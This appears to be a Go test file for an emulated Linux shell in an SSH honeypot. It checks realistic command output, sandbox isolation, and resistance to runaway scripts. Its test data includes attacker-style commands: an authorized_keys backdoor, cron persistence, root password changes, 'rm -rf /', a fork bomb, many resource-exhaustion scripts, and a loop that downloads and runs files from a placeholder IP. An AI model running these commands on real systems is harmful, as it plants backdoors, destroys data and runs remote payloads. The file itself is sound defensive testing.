package shell

import (
	"bytes"
	"context"
	"net/netip"
	"os"
	"os/user"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// The order of files in a directory, for example, depends on it.
func init() { contentSecret.Store(new([32]byte)) }

// Every session comes from another address, and so gets a fresh machine.
var testClient atomic.Uint32

var testHost = sync.OnceValue(func() *Host {
	h := NewHost("web01", Installation{}, map[string]string{"ubuntu": "ubuntu"})
	h.PublicIP = netip.MustParseAddr("198.51.99.7")
	return h
})

func nextClient() netip.AddrPort {
	n := testClient.Add(1)
	return netip.AddrPortFrom(netip.AddrFrom4([4]byte{100, byte(n >> 16), byte(n >> 8), byte(n)}), 4711)
}

func newSession(user string) *Session {
	return testHost().NewSession(user, "password", nextClient(), netip.MustParseAddrPort("198.51.100.7:22"), func(string, bool) {})
}

func run(t *testing.T, s *Session, script, stdin string) (string, int) {
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	var out bytes.Buffer
	status, _ := s.Exec(ctx, script, strings.NewReader(stdin), &out, &out, nil, nil)
	return out.String(), status
}

func TestScripts(t *testing.T) {
	tests := []struct {
		script, stdin, want string
		status              int
	}{
		// What bots run first.
		{"cat /proc/cpuinfo | grep name | wc -l", "", "4\n", 0},
		{"cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'", "", "Intel(R) Xeon(R) CPU E5-2680 v4 @\n", 0},
		{"free -m | grep Mem | awk '{print NF, $2, $5}'", "", "7 7940 1\n", 0},
		{"df -h | head -n 2 | awk 'FNR == 2 {print $2;}'", "", "795M\n", 0},
		{"which ls; uname -m", "", "/usr/bin/ls\nx86_64\n", 0},
		{"/bin/busybox ECCHI", "", "ECCHI: applet not found\n", 127},
		{`echo -e "\x6F\x6B"; echo -ne '\x7fELF' | base64`, "", "ok\nf0VMRg==\n", 0},
		{"head -c 4 /bin/ls | base64", "", "f0VMRg==\n", 0},
		{`cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAA x">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~; cat .ssh/authorized_keys; stat -c %a .ssh`, "", "ssh-rsa AAAA x\n700\n", 0},
		{"cd /tmp || cd /var/run; pwd; crontab -l", "", "/tmp\nno crontab for root\n", 1},
		{"(crontab -l 2>/dev/null; echo '* * * * * /tmp/x') | crontab -; crontab -l", "", "* * * * * /tmp/x\n", 0},
		{"echo root:abc | chpasswd | bash", "", "", 0},
		{"nosuch; echo $?", "", "bash: line 1: nosuch: command not found\n127\n", 0},
		{"cpus=$( (nproc || grep -c ^processor /proc/cpuinfo) 2>/dev/null | head -1); echo \"CPUS:$cpus\"", "", "CPUS:4\n", 0},
		{`lscpu | awk -F: '/Model name/ {gsub(/^ +/,"",$2); print $2; exit}'`, "", "Intel(R) Xeon(R) CPU E5-2680 v4 @ 2.40GHz\n", 0},

		// The language.
		{"for i in 1 2 3; do echo -n $i; done; i=0; while [ $i -lt 3 ]; do i=$((i+1)); [ $i = 2 ] && continue; echo n$i; done", "", "123n1\nn3\n", 0},
		{"for i in 1 2; do for j in a b; do [ $j = b ] && continue 2; echo $i$j; done; done; for i in 1 2; do break; done; echo $i", "", "1a\n2a\n1\n", 0},
		{"f() { echo $1 $#; return 3; }; f a b; echo $?", "", "a 2\n3\n", 0},
		{"case abc in x) echo x;; a*|z) echo a;; *) echo other;; esac", "", "a\n", 0},
		{"x=1; (x=2; exit 5); echo $x $?; echo a | read x; echo $x", "", "1 5\n1\n", 0},
		{"a=(x y z); echo ${a[1]} ${#a[@]}; s=hello; echo ${s:1:3} ${s/l/L} ${s^^} ${n:-none}", "", "y 3\nell heLlo HELLO none\n", 0},
		{"[[ abc == a* && 5 -gt 3 ]] && echo yes; [ -d /etc -a ! -f /etc ] && echo dir; [ -x /bin/ls ]; echo $?", "", "yes\ndir\n0\n", 0},
		{"X=1 env | grep ^X=; echo \"[$X]\"; export Y=2; bash -c 'echo $Y $0 $1' a b", "", "X=1\n[]\n2 a b\n", 0},
		{"echo out; echo err >&2; ls /nope 2>/dev/null; echo $?; echo x &>/dev/null", "", "out\nerr\n2\n", 0},
		{"exec >/tmp/o; echo hidden; cat /tmp/o >&2", "", "hidden\n", 0},
		{"cat <<A; cat <<'B'\n$((1+1))\nA\n$((1+1))\nB", "", "2\n$((1+1))\n", 0},
		{"echo before\nif then; echo x", "", "before\nbash: -c: line 2: syntax error near unexpected token `then'\nbash: -c: line 2: `if then; echo x'\n", 2},
		{"echo skipped; if then", "", "bash: -c: line 1: syntax error near unexpected token `then'\nbash: -c: line 1: `echo skipped; if then'\n", 2},
		{"exit 3\n)", "", "", 3},
		{"printf -v x %03d 7; echo $x", "", "007\n", 0},
		{"! true; echo $?; true && false || echo no", "", "1\nno\n", 0},
		{"while read a b; do echo $b-$a; done", "1 x\n2 y\n", "x-1\ny-2\n", 0},

		// Files.
		{"mkdir /tmp/t; cd /tmp/t; touch a1 a2 .h b; echo a* *x '*'; ls; rm a?; ls -A", "", "a1 a2 *x *\na1\na2\nb\n.h\nb\n", 0},
		{"mkdir -p /tmp/d/e; echo hi > /tmp/d/e/f; cp -r /tmp/d /tmp/c; mv /tmp/c/e/f /tmp/g; cat /tmp/g; find /tmp -type f | sort", "", "hi\n/tmp/d/e/f\n/tmp/g\n", 0},
		{"ln -s /etc/hostname /tmp/l; cat /tmp/l; readlink /tmp/l; rm /tmp/l; cat /etc/hostname", "", "web01\n/etc/hostname\nweb01\n", 0},
		{"printf '#!/bin/sh\\necho $1; exit 4' > /tmp/s; /tmp/s; chmod +x /tmp/s; /tmp/s arg", "", "bash: line 1: /tmp/s: Permission denied\narg\n", 4},
		{"echo x > /etc; echo y > /no/file; cat /etc", "", "bash: line 1: /etc: Is a directory\nbash: line 1: /no/file: No such file or directory\ncat: /etc: Is a directory\n", 1},
		{"dd if=/dev/zero of=/tmp/z bs=1M count=5 2>/dev/null; wc -c /tmp/z; rm -rf /; rm -rf /etc; ls /etc", "", "5242880 /tmp/z\nrm: it is dangerous to operate recursively on '/'\nrm: use --no-preserve-root to override this failsafe\nls: cannot access '/etc': No such file or directory\n", 2},

		// Text.
		{"sort | uniq -c | sort -rn | head -1", "a\nb\nb\n", "      2 b\n", 0},
		{"sed -n '2,3p;$p'; echo hello | sed -E 's/(h)(e)/\\2\\1/;s/l/L/2'", "1\n2\n3\n4\n", "2\n3\n4\nehlLo\n", 0},
		{"echo a:b:c | cut -d: -f1,3; echo abc | tr a-c A-C; echo ' x ' | tr -d ' '; seq 3 | tail -n +2 | xargs", "", "a:c\nABC\nx\n2 3\n", 0},
		{`awk 'BEGIN{x=2} {s+=$1; n[$2]++} NR==2{print "two"} END{printf "%d %s %.1f\n", s, n["a"], x/4}'`, "1 a\n2 a\n", "two\n3 2 0.5\n", 0},
		{`awk '!seen[$0]++'; echo "a b c" | awk '{print $NF; $2=""; print; if (NF>5) print "x"; else print length($1) }'`, "1\n1\n2\n", "1\n2\nc\na  c\n1\n", 0},
		{"grep -c a; echo 'x+y' | grep 'x+y'; echo ab | grep -oE 'a|b'; echo a | grep -q b; echo $?", "a\nb\na\n", "2\nx+y\na\nb\n1\n", 0},
	}
	for _, tt := range tests {
		got, status := run(t, newSession("root"), tt.script, tt.stdin)
		if got != tt.want || status != tt.status {
			t.Errorf("$ %s\ngot  %q, %d\nwant %q, %d", tt.script, got, status, tt.want, tt.status)
		}
	}
}

// Checks that attackers use to recognise a honeypot.
func TestHoneypotChecks(t *testing.T) {
	tests := []struct{ script, want string }{
		{"/bin/busybox cat /proc/self/exe | head -c 4 | base64; readlink /proc/self/exe; readlink /proc/$$/exe; cat /proc/$$/comm", "f0VMRg==\n/usr/bin/readlink\n/usr/bin/bash\ncat\n"},
		{"cat /proc/1/comm; cat /proc/1/cgroup; grep TracerPid /proc/self/status; cat /proc/self/exe | head -c 4 | base64", "systemd\n0::/init.scope\nTracerPid:\t0\nf0VMRg==\n"},
		{"ls --help | wc -l; cat --help | head -1; ls --version | head -1; env ls --version | head -1", "139\nUsage: cat [OPTION]... [FILE]...\nls (GNU coreutils) 9.4\nls (GNU coreutils) 9.4\n"},
		{"echo Hi | cat -n; echo $((712*177+50)); set -- a b; echo \"$#|$1|$2\"", "     1\tHi\n126074\n2|a|b\n"},
		// Copies, links and moved programs do what the original does.
		{"cp /bin/echo /tmp/e; /tmp/e hi; cat /bin/id > /tmp/i; chmod +x /tmp/i; /tmp/i -u; ln -s /bin/busybox /tmp/whoami; /tmp/whoami; mv /bin/id /tmp/j; /tmp/j -u; id", "hi\n0\nroot\n0\nbash: line 1: id: command not found\n"},
		{"cp /bin/md5sum /tmp/ls; echo a | /tmp/ls; ln -s /bin/md5sum /tmp/x; echo a | /tmp/x", "60b725f10c9c85c70d97880dfe8191b3  -\n60b725f10c9c85c70d97880dfe8191b3  -\n"},
		{"echo -e '\\x7fELFjunk' > /tmp/x; chmod +x /tmp/x; /tmp/x; echo $?", "bash: line 1: /tmp/x: cannot execute binary file: Exec format error\n126\n"},
		{"printf '#!/no\\n' > /tmp/x; chmod +x /tmp/x; /tmp/x; echo $?", "bash: line 1: /tmp/x: cannot execute: required file not found\n127\n"},
		// Changes are visible afterwards.
		{"useradd -m bob; su bob -c id; ls -ld /home/bob | cut -d' ' -f3; userdel -r bob; id bob; ls /home", "uid=1001(bob) gid=1001(bob) groups=1001(bob)\nbob\nuserdel: bob mail spool (/var/mail/bob) not found\nid: ‘bob’: no such user\nubuntu\n"},
		{"pgrep cron; kill 611; pgrep cron; ls /proc/611; kill 611", "611\nls: cannot access '/proc/611': No such file or directory\nbash: line 1: kill: (611) - No such process\n"},
		{"systemctl stop cron; systemctl is-active cron; systemctl start cron; systemctl is-active cron", "inactive\nactive\n"},
		{"grep -c 'Accepted password for root from 100[.0-9]* port 4711 ssh2$' /var/log/auth.log", "1\n"},
		// Tools.
		{"openssl version | cut -c1-14; echo -n abc | openssl md5; echo YWJj | openssl enc -base64 -d", "OpenSSL 3.0.13\nMD5(stdin)= 900150983cd24fb0d6963f7d28e17f72\nabc"},
		{"python3 -V; python3 -c 'print(1+1)'; python3 -c \"import os; os.system('id -u')\"; perl -e 'print \"a\\n\"'", "Python 3.12.3\n2\n0\na\n"},
		{"printf '#!/usr/bin/env python3\\nprint(\"hi\")\\n' > /tmp/p; chmod +x /tmp/p; /tmp/p", "hi\n"},
		{"mkdir -p d/e; echo hi > d/e/f; tar czf x.tgz d; rm -r d; tar tf x.tgz; tar xzf x.tgz; cat d/e/f; gzip d/e/f; ls d/e; zcat d/e/f.gz", "d/\nd/e/\nd/e/f\nhi\nf.gz\nhi\n"},
		{"dpkg -l | grep -c '^ii  openssl '; ping -c 1 localhost | grep -c 'ttl=64'", "1\n1\n"},
	}
	for _, tt := range tests {
		if got, _ := run(t, newSession("root"), tt.script, ""); got != tt.want {
			t.Errorf("$ %s\ngot  %q\nwant %q", tt.script, got, tt.want)
		}
	}
}

// program returns the start of an executable for the given ELF class and
// machine, optionally with a dynamic loader.
func program(class, machine byte, loader string) string {
	b := make([]byte, 64+56)
	copy(b, "\x7fELF")
	b[4], b[5], b[6], b[16], b[18] = class, 1, 1, 2, machine
	if class == 1 {
		b[28], b[42], b[44] = 52, 32, 1
		return string(b)
	}
	b[32], b[54], b[56] = 64, 56, 1
	if loader != "" {
		b[64], b[72], b[96] = 3, 120, byte(len(loader)+1)
	}
	return string(b) + loader + "\x00"
}

func TestUploadedPrograms(t *testing.T) {
	more := strings.Repeat("\x90", 70<<10) // bots are not small
	for name, tt := range map[string]struct {
		data, want string
		status     int
	}{
		"static x86-64":  {program(2, 62, "") + more, "", 0},
		"dynamic x86-64": {program(2, 62, "/lib64/ld-linux-x86-64.so.2") + more, "", 0},
		"musl":           {program(2, 62, "/lib/ld-musl-x86_64.so.1"), "bash: line 1: /tmp/bot: cannot execute: required file not found\n", 127},
		"i386":           {program(1, 3, "") + more, "", 0},
		"arm64":          {program(2, 183, ""), "bash: line 1: /tmp/bot: cannot execute binary file: Exec format error\n", 126},
		"truncated":      {program(2, 62, "")[:70], "bash: line 1: /tmp/bot: cannot execute binary file: Exec format error\n", 126},
	} {
		s := newSession("root")
		got, status := run(t, s, "cat > /tmp/bot; chmod +x /tmp/bot; /tmp/bot -d", tt.data)
		if got != tt.want || status != tt.status {
			t.Errorf("%s: got %q, %d", name, got, status)
		}
		count := "1\n"
		if tt.status != 0 {
			count = "0\n"
		}
		// It keeps running until it is killed.
		if got, _ := run(t, s, "pgrep -x bot | wc -l; pkill bot; pgrep bot", ""); got != count {
			t.Errorf("%s: %q processes, want %q", name, got, count)
		}
	}
}

// The expected values come from OpenSSL 3.5.
// TestProgramsThatPrint uses real programs, compiled from the C files next to
// them.
func TestProgramsThatPrint(t *testing.T) {
	for name, want := range map[string]string{"hello": "OK-7731\n", "two": "first line\n100% sure\n", "raw": "raw hello\n", "bot": ""} {
		data, err := os.ReadFile("testdata/programs/" + name)
		if err != nil {
			t.Fatal(err)
		}
		if got, _ := run(t, newSession("root"), "cat > /tmp/x; chmod +x /tmp/x; /tmp/x", string(data)); got != want {
			t.Errorf("%s: got %q, want %q", name, got, want)
		}
	}
}

func FuzzProgramOutput(f *testing.F) {
	for _, name := range []string{"hello", "raw"} {
		data, _ := os.ReadFile("testdata/programs/" + name)
		f.Add(data)
	}
	f.Fuzz(func(t *testing.T, data []byte) { programOutput(data) })
}

func TestHashPassword(t *testing.T) {
	const long = "a much longer password than sixty-four characters, to be sure that blocks wrap around"
	for _, tt := range [][3]string{
		{"1", "abc", "$1$saltsalt$7fq7ZEc75157blrz18yX./"},
		{"1", "", "$1$saltsalt$5Jhcit4zN9UlGiA0txPkO0"},
		{"1", long, "$1$saltsalt$U7tNEpRiPUEQfD5eqdC7k/"},
		{"apr1", "abc", "$apr1$saltsalt$zhKfaBR/mDskmmm4DCE1K."},
		{"5", "abc", "$5$saltsalt$yq1e3uCn05golCpAZpAtIJ0t3Ir9d/WUXXo2ps/jrkD"},
		{"5", long, "$5$saltsalt$MDGb9gb7wgd1gyzzX758Bj/lyU9g2qX/WqLhPMZ985."},
		{"6", "abc", "$6$saltsalt$mXmsbOzRhx9FdAbQCUHYMV8i33aUx8FUsjR813r/Te3OUwcAdbwkebLKfLOfUCihpvpN7Ji1TH3bltSG02PNE1"},
		{"6", long, "$6$saltsalt$hp4H..gGh7/WBWYfH.gGPItN.iho71p1SjeW5T0vFToZ0g0jnX1WW32qEtzzOtXhPAcE35VHI8.ftoqPON3ts1"},
	} {
		if got := hashPassword(tt[0], tt[1], "saltsalt"); got != tt[2] {
			t.Errorf("hashPassword(%s, %.10q) = %s, want %s", tt[0], tt[1], got, tt[2])
		}
	}
	hashPassword("5", "", "") // must not crash
	hashPassword("6", "", "")
}

func TestUserPermissions(t *testing.T) {
	got, _ := run(t, newSession("ubuntu"), "whoami; pwd; cat /etc/shadow; echo x > /etc/passwd; ls /root; sudo head -c 5 /etc/shadow; sudo su -c whoami", "")
	want := `ubuntu
/home/ubuntu
cat: /etc/shadow: Permission denied
bash: line 1: /etc/passwd: Permission denied
ls: cannot open directory '/root': Permission denied
root:root
`
	if got != want {
		t.Errorf("got\n%s\nwant\n%s", got, want)
	}
}

func TestSessionsShareFilesButVisitsDoNot(t *testing.T) {
	first := newSession("root")
	run(t, first, "echo 1 > /tmp/x", "")
	if got, _ := run(t, first, "cat /tmp/x", ""); got != "1\n" {
		t.Errorf("second command of a visit sees %q", got)
	}
	if got, status := run(t, newSession("root"), "cat /tmp/x", ""); status == 0 {
		t.Errorf("another visit sees %q", got)
	}
}

// Nothing about the real machine may show through.
func TestHostDoesNotLeak(t *testing.T) {
	t.Setenv("LEAK", "leaked")
	real, err := user.Current()
	if err != nil {
		t.Fatal(err)
	}
	name := real.Username[strings.LastIndexByte(real.Username, '\\')+1:]
	name = strings.ReplaceAll(name, " ", "")
	hostname, _ := os.Hostname()
	dir, _ := os.Getwd()
	got, _ := run(t, newSession("root"), "unset BASH_EXECUTION_STRING; echo ~"+name+" $LEAK; env; set; pwd; hostname; ls /; cat "+strings.ReplaceAll(dir, `\`, "/")+"/shell.go 2>/dev/null; echo *; echo /*", "")
	for _, secret := range []string{"leaked", hostname, real.HomeDir, dir, "shell.go\n", "eval.go"} {
		if secret != "" && strings.Contains(got, secret) {
			t.Errorf("output reveals %q:\n%s", secret, got)
		}
	}
	if !strings.HasPrefix(got, "~"+name+"\n") {
		t.Errorf("~%s was looked up: %.100s", name, got)
	}
}

// Each script tries to run forever, use up memory or overflow the stack. It
// has to stop with its context, without taking much memory meanwhile.
func TestHostileScripts(t *testing.T) {
	scripts := map[string]string{
		"fork bomb":             ":(){ :|:& };:",
		"busy loop":             "while :; do :; done",
		"silent yes":            "yes > /dev/null",
		"doubling":              "a=xxxxxxxx; while :; do a=$a$a; done",
		"doubling words":        "a='x x x x'; while :; do a=\"$a $a\"; set -- $a $a $a $a; done",
		"array growth":          "while :; do a+=(xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx); done",
		"many variables":        "i=0; while :; do i=$((i+1)); eval v$i=$i; done",
		"braces":                "echo {1..100000000}; echo {1..1000}{1..1000}{1..1000}",
		"replace":               "a=$(yes | head -c 60000 | tr -d '\\n'); while :; do echo ${a//y/$a} > /dev/null; done",
		"printf width":          "printf %1000000000d 1; printf '%*d' 1000000000 1; printf %.1000000000f 1",
		"awk width":             "echo | awk '{printf \"%9999999999d\", 1; while(1);}'",
		"seq":                   "seq 1 9000000000000000000 | wc -l; seq 1 9000000000000000000 > /dev/null",
		"recursion":             "f(){ f; }; f",
		"subshell recursion":    "f(){ (f); }; f; g(){ echo $(g); }; g",
		"eval recursion":        `x='eval "$x"'; eval "$x"`,
		"script recursion":      "echo '/tmp/r; /tmp/r' > /tmp/r; chmod +x /tmp/r; /tmp/r",
		"xargs recursion":       "f(){ echo a | xargs f; }; sudo sudo sudo sudo bash -c 'bash -c \"bash\"'",
		"deep directories":      "while :; do mkdir a; cd a; done",
		"fill disk":             "while :; do cat /bin/bash >> /tmp/f; done",
		"append to itself":      "echo x > /tmp/f; while :; do cat /tmp/f >> /tmp/f; done",
		"glob":                  "echo /*/../*/../*/../*/../*/../*/../*/../*",
		"copy into itself":      "while :; do cp -r / /tmp/x; done",
		"nested find":           `find / -exec find / -exec find / \; \;`,
		"endless input":         "cat /dev/zero | md5sum; sort /dev/zero | tail -1; md5sum /dev/urandom",
		"endless line":          "read x < /dev/zero; base64 /dev/urandom > /tmp/x; tac /dev/urandom",
		"huge dd":               "dd if=/dev/zero of=/tmp/x bs=1G count=9999999999; dd if=/dev/urandom of=/tmp/x bs=1G count=1000000; cat /tmp/x > /dev/null",
		"nested substitution":   strings.Repeat("$(", 9000) + strings.Repeat(")", 9000),
		"nested parentheses":    strings.Repeat("( ", 9000) + "id" + strings.Repeat(" )", 9000),
		"nested arithmetic":     "echo $((" + strings.Repeat("(", 9000) + "1" + strings.Repeat(")", 9000) + "))",
		"nested test":           "[ " + strings.Repeat("( ", 9000) + "a" + strings.Repeat(" )", 9000) + " ]; [[ " + strings.Repeat("! ", 9000) + "a ]]",
		"nested awk":            "awk '{print " + strings.Repeat("(", 9000) + "1" + strings.Repeat(")", 9000) + "}'",
		"long pipeline":         "yes" + strings.Repeat(" | cat", 3000),
		"sleep":                 "sleep infinity",
		"script as interpreter": "printf '#!/tmp/a\\n' > /tmp/a; chmod +x /tmp/a; /tmp/a; printf '#!/usr/bin/env python3\\nimport os; os.system(\"/tmp/p; /tmp/p\")' > /tmp/p; chmod +x /tmp/p; /tmp/p",
		"gzip bomb":             "dd if=/dev/zero bs=1M count=200 | gzip > /tmp/z; dd if=/dev/zero of=/tmp/big bs=1G count=50; gzip -k /tmp/big; while :; do zcat /tmp/big.gz /tmp/z > /dev/null; done",
		"tar in a loop":         "while :; do tar czf /tmp/t.tgz /etc /tmp /usr; tar xzf /tmp/t.tgz -C /tmp; done",
		"password hashes":       "while :; do openssl passwd -6 a b c d e f g h; done > /dev/null",
		"many programs":         "echo; printf '\\177ELF' > /tmp/x; while :; do cp /usr/sbin/cron /tmp/c$RANDOM; /tmp/c*; useradd u$RANDOM; kill 1 655; done",
		"without /proc":         "rm -rf /proc /etc; ln -s /tmp /proc; while :; do id; ls /proc; ps; done",
		"perl loop":             "perl -e 'while(1){}'",
		"perl memory":           "perl -e 'while(1){push @a, \"x\" x 100000 . $i++}'",
		"perl doubling":         "perl -e '$a=\"x\"; while(1){$a.=$a}'",
		"perl hash":             "perl -e 'while(1){$h{$i++}=[1..1000]}'",
		"perl recursion":        "perl -e 'sub f{my $x=\"y\" x 10000; f(); $x} f()'",
		"perl regex":            "perl -e '(\"a\" x 100000) =~ /(a*)*b/; (\"a\" x 30) =~ /^(a|aa|a?)+$b/ while 1'",
		"perl nested":           "perl -e 'print " + strings.Repeat("(", 9000) + "1" + strings.Repeat(")", 9000) + "'",
		"perl processes":        "perl -e 'while(1){system \"perl -e 1; id\"; fork; `id`}'",
		"perl width":            "perl -e 'printf \"%999999999d %.999999999f\", 1, 1; print \"a\" x 1e12; @a=(1)x1e12; $a[1e12]=1'",
		"perl eval":             "perl -e '$s=q(eval $s); eval $s'; perl -e 'while(1){eval {die \"x\" x 100000}; push @e, $@}'",
		"perl sockets":          "perl -MIO::Socket -e 'while(1){push @s, IO::Socket::INET->new(PeerAddr=>\"127.0.0.1:22\")}'",
		"sed loop":              "echo a | sed ':a; s/a/aa/g; ta'; echo a | sed ':a;G;h;ba'",
		"awk gsub":              "awk 'BEGIN{s=\"a\"; while(1) gsub(/a/,\"aa\",s)}'; awk 'BEGIN{s=\"a\"; while(1) {s=s s; split(s,x,\"\")}}'",
		"perl gsub":             "perl -e '$s=\"a\"; while(1){$s =~ s/a/aa/g}'; perl -e '$s=\"a\"; while(1){$s.=$s; @x=split //,$s; @y=$s=~/a/g}'",
		"python sub":            "python3 -c 'import re\ns=\"a\"\nwhile 1: s=re.sub(\"a\",\"aa\",s); re.findall(\"a\",s); s.split(\"a\"); list(s)'",
		"grep matches":          "head -c 60000000 /dev/zero | tr '\\0' a | grep -o a | tail -n 1; head -c 60000000 /dev/zero | tr '\\0' a | sed 's/a/b/g' | wc -c; head -c 60000000 /dev/zero | tr '\\0' a | fold -w 1 | sort | uniq -c",
		"tools with long lines": "head -c 60000000 /dev/zero | tr '\\0' ' ' > /tmp/l; for t in 'rev' 'cut -c 1-' 'column -t' 'expand' 'fmt' 'wc -w' 'xxd' 'od' 'hexdump -C' 'strings' 'nl' 'tac' 'paste - -' 'xargs' 'tr -s a' 'jq .' 'base64' 'awk {print}' 'vim -' 'python3 -' 'perl -' 'sh' 'crontab -' 'patch' 'openssl base64 -d' 'xxd -r -p' 'uudecode' 'gzip -d' 'shuf' 'split' 'comm - /tmp/l' 'join - /tmp/l' 'diff - /tmp/l'; do $t < /tmp/l > /dev/null & done; wait",
		"awk memory":            "awk 'BEGIN{while(1) a[i++]=a[i-1] \"xxxxxxxxxxxxxxxx\"}'; awk 'function f(){f()} BEGIN{f()}'",
		"dash loop":             "sh -c 'while :; do :; done' & dash -c 'x=a; while :; do x=$x$x; done'; sh -c 'f(){ f; }; f'",
		"dash nested":           "sh -c '" + strings.Repeat("(", 9000) + "id" + strings.Repeat(")", 9000) + "'; sh -c 'echo " + strings.Repeat("$((", 3000) + "1" + strings.Repeat("))", 3000) + "'",
		"dash recursion":        "echo 'sh /tmp/d; sh /tmp/d' > /tmp/d; sh /tmp/d",
		"diff":                  "seq 1 100000 > /tmp/a; seq 50000 -1 1 > /tmp/b; while :; do diff /tmp/a /tmp/b | patch /tmp/a; done",
		"cron table":            "yes '* * * * * id' | head -n 200000 | crontab -; while :; do crontab -l | crontab -; done",
		"downloads":             "while :; do wget -q http://192.0.2.1/x -O /tmp/x; curl -s http://192.0.2.1/y >> /tmp/y; chmod +x /tmp/x; /tmp/x; done",
		"editors at once":       "for i in $(seq 1000); do vim /tmp/$i & nano /tmp/$i & less /etc/passwd & done; wait",
		"output flood":          "while :; do echo xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx; done",
	}
	const limit = 2 * time.Second
	stop := make(chan struct{})
	peak := make(chan uint64)
	go func() {
		var most uint64
		for {
			select {
			case <-stop:
				peak <- most
				return
			case <-time.After(20 * time.Millisecond):
				var m runtime.MemStats
				runtime.ReadMemStats(&m)
				most = max(most, m.HeapInuse+m.StackInuse)
			}
		}
	}()
	t.Run("all", func(t *testing.T) {
		for name, script := range scripts {
			t.Run(name, func(t *testing.T) {
				t.Parallel()
				ctx, cancel := context.WithTimeout(context.Background(), limit)
				defer cancel()
				begin := time.Now()
				newSession("root").Exec(ctx, script, strings.NewReader("line\n"), discard{}, discard{}, nil, nil)
				if took := time.Since(begin); took > limit+5*time.Second {
					t.Errorf("still ran %s after its context ended", took-limit)
				}
			})
		}
	})
	close(stop)
	most := <-peak
	t.Logf("peak memory %d MiB for up to %d scripts at once", most>>20, runtime.GOMAXPROCS(0))
	if most > 3<<29 { // of all that run at once
		t.Errorf("scripts used %d MiB", most>>20)
	}
}

type discard struct{}

func (discard) Write(p []byte) (int, error) { return len(p), nil }

func TestThrottleLimitsCPU(t *testing.T) {
	ctx, cancel := context.WithTimeout(context.Background(), 300*time.Millisecond)
	defer cancel()
	s := newSession("root")
	s.usage.spent.Store(int64(freeTime) + 1)
	commands := 0
	for ; ctx.Err() == nil; commands++ { // each is short, but they add up
		s.Exec(ctx, "true", strings.NewReader(""), discard{}, discard{}, nil, nil)
	}
	if commands > 300 {
		t.Errorf("%d commands in 300 ms after the free time", commands)
	}
}

// Channels of one connection share a session.
func TestCommandsAtOnce(t *testing.T) {
	s := newSession("root")
	var running sync.WaitGroup
	for i := range 10 {
		running.Go(func() {
			dir := "/tmp/d" + itoa(i)
			got, _ := run(t, s, "for i in 1 2 3 4 5 6 7 8 9; do mkdir -p "+dir+"; echo $i >> "+dir+"/f; ls -R /tmp >/dev/null; rm -f /tmp/shared; echo x > /tmp/shared; done; wc -l < "+dir+"/f; echo $$ > /dev/null", "")
			if got != "9\n" {
				t.Errorf("got %q", got)
			}
		})
	}
	running.Wait()
}

func FuzzExec(f *testing.F) {
	for _, s := range []string{"echo $(ls /) | awk '{print $1}' | sed 's/a/b/'", "x=(1 2); for i in ${x[@]}; do echo $i; done > /tmp/f", "[ a = b ] || find / -name '*x*'", "head -c5 /dev/zero|tr '\\0' a", "awk 'BEGIN{x[1]=2; print substr(\"abc\",2), x[1]}'", "sort -k2 -n /etc/passwd | cut -d: -f1-3 | uniq -c", "chmod u+x /tmp; ls -laR /etc; stat /", "tar czf x /etc; tar xf x; gzip x; openssl passwd -1 a", "python3 -c 'print(1+1)'; useradd -m a; su a -c id; kill 655", "cat /proc/self/status; cp /bin/ls /tmp/x; /tmp/x --help", "date +%s%N; free -h; df; ps aux; test ! -e x"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, script string) {
		ctx, cancel := context.WithTimeout(context.Background(), 200*time.Millisecond)
		defer cancel()
		newSession("root").Exec(ctx, script, strings.NewReader("some input\n"), discard{}, discard{}, nil, nil)
	})
}
